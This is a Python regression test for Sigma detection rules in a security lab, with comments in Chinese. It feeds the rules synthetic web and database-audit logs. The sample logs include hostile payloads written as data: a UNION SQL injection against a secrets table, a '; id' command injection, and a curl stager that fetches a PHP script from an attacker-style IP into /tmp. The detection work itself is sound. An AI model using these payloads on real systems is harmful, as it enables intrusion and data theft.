#!/usr/bin/env python3
# 检测规则的回归测试：不依赖环境，喂合成日志行，断言该命中的命中、不该命中的不命中
#
# 为什么要有：sigma-check.py 平时是对着活日志跑的，环境一改（或者日志被清），
# 规则有没有写错就看不出来了。这里用固定的日志样本做断言，跑一次就知道规则有没有退化。
# 用法：python3 /root/lab/tests/test_sigma.py
# 退出码：0 = 全部通过；1 = 有用例失败

import glob
import importlib.util
import os
import sys

import yaml

LAB = '/root/lab'
SPEC = importlib.util.spec_from_file_location('sc', f'{LAB}/scripts/sigma-check.py')
sc = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(sc)


def web(host, uri, status='200', size='1200', method='GET', ip='10.10.10.10'):
    return (f'2026-12-13T19:00:00+08:00 xbw123 {host}[311] {ip} - - '
            f'[13/Dec/2026:11:00:00 +0000] "{method} {uri} HTTP/1.1" {status} {size} "-" "curl/8.14.1"')


def db(cmd, user, sql=''):
    return (f'2026-12-13T19:00:00+08:00 xbw123 dbaudit[311] db-audit '
            f'time=2026-12-13 11:00:00.000000 thread=9 cmd={cmd} user={user} sql={sql}')


CORPUS = '\n'.join([
    # --- web ---
    web('web', '/search.fixed.php?q=%E7%94%B5%E8%84%91'),                                  # 正常搜索
    web('web', '/search.php?q=%27+UNION+SELECT+1%2c1%2cnote%2c0+FROM+secrets+--+'),        # 注入
    web('web', '/tools.php?host=127.0.0.1%3b+id'),                                          # 命令注入
    web('web', '/tools.php?host=10.10.20.50'),                                              # 正常解析
    web('web', '/tools.php?host=127.0.0.1%3b+curl+-s+http%3a%2f%2f10.10.10.10%3a8000%2fx.php+-o+%2ftmp%2fx.php'),  # 落地脚本
    # --- files ---
    web('files', '/%E5%91%98%E5%B7%A5%E8%96%AA%E9%85%AC%E8%A1%A8.csv'),                    # 机密文档被下载
    web('files', '/index.html'),                                                            # 普通页面
    # --- 数据库审计 ---
    db('Connect', '[root] @ [10.10.20.20]', 'root@10.10.20.20 on corp using TCP/IP'),       # 远程 root 连接
    db('Connect', '[root] @ localhost []', 'root@localhost on  using Socket'),              # 本机连接
    db('Query', 'root[root] @ [10.10.20.20]', 'SELECT id, note FROM corp.secrets'),         # 攻击者查机密
    db('Query', 'root[root] @ [10.10.20.61]', 'SELECT id, note FROM corp.secrets'),         # 采集器自己（应被过滤）
    db('Query', 'root[root] @ [10.10.20.20]', "SELECT id, username, role FROM users WHERE username = 'admin'"),  # 正常业务
])


# 暴力破解是聚合规则：同一 IP 5 分钟内失败超过 10 次才算
BRUTE_CORPUS = '\n'.join(
    [web('web', '/login.php', method='POST', ip='10.10.10.1') for _ in range(12)]
    + [web('web', '/login.php', method='POST', ip='10.10.10.2') for _ in range(3)]
)


def load(name):
    return yaml.safe_load(open(f'{LAB}/detection/sigma/{name}', encoding='utf-8'))


def main():
    web_events, mysql_events = sc.parse(CORPUS)
    brute_events, _ = sc.parse(BRUTE_CORPUS)
    print(f'合成样本：web/files 事件 {len(web_events)} 条，数据库审计事件 {len(mysql_events)} 条')
    print()

    cases = [
        ('web-sql-injection.yml', web_events, 1, '正常搜索不报，UNION 注入报 1 条'),
        ('web-command-injection.yml', web_events, 2, '正常解析不报，命令注入和落地脚本各报 1 条'),
        ('web-stager-download.yml', web_events, 1, '只有带 curl+http 的那条报'),
        ('files-secret-download.yml', web_events, 1, '普通页面不报，机密文档下载报 1 条'),
        ('mysql-remote-root-connect.yml', mysql_events, 1, '本机连接不报，远程 root 连接报 1 条'),
        ('mysql-sensitive-query.yml', mysql_events, 1, '采集器自己的查询被过滤，只报攻击者那条'),
        ('web-login-bruteforce.yml', brute_events, 1, '12 次失败的 IP 报，3 次的 IP 不报（聚合阈值）'),
    ]

    failed = 0
    for name, events, expect, desc in cases:
        rule = load(name)
        hits, _ = sc.evaluate(rule, events)
        got = len(hits)
        if got == expect:
            print(f'  [通过] {name:32s} 命中 {got}（期望 {expect}）  {desc}')
        else:
            print(f'  [失败] {name:32s} 命中 {got}（期望 {expect}）  {desc}')
            failed += 1

    total = len(glob.glob(f'{LAB}/detection/sigma/*.yml'))
    print()
    print(f'规则共 {total} 条，测试覆盖 {len(cases)} 条')
    if failed:
        print(f'结论：{failed} 条用例失败')
        return 1
    print('结论：全部通过')
    return 0


if __name__ == '__main__':
    sys.exit(main())
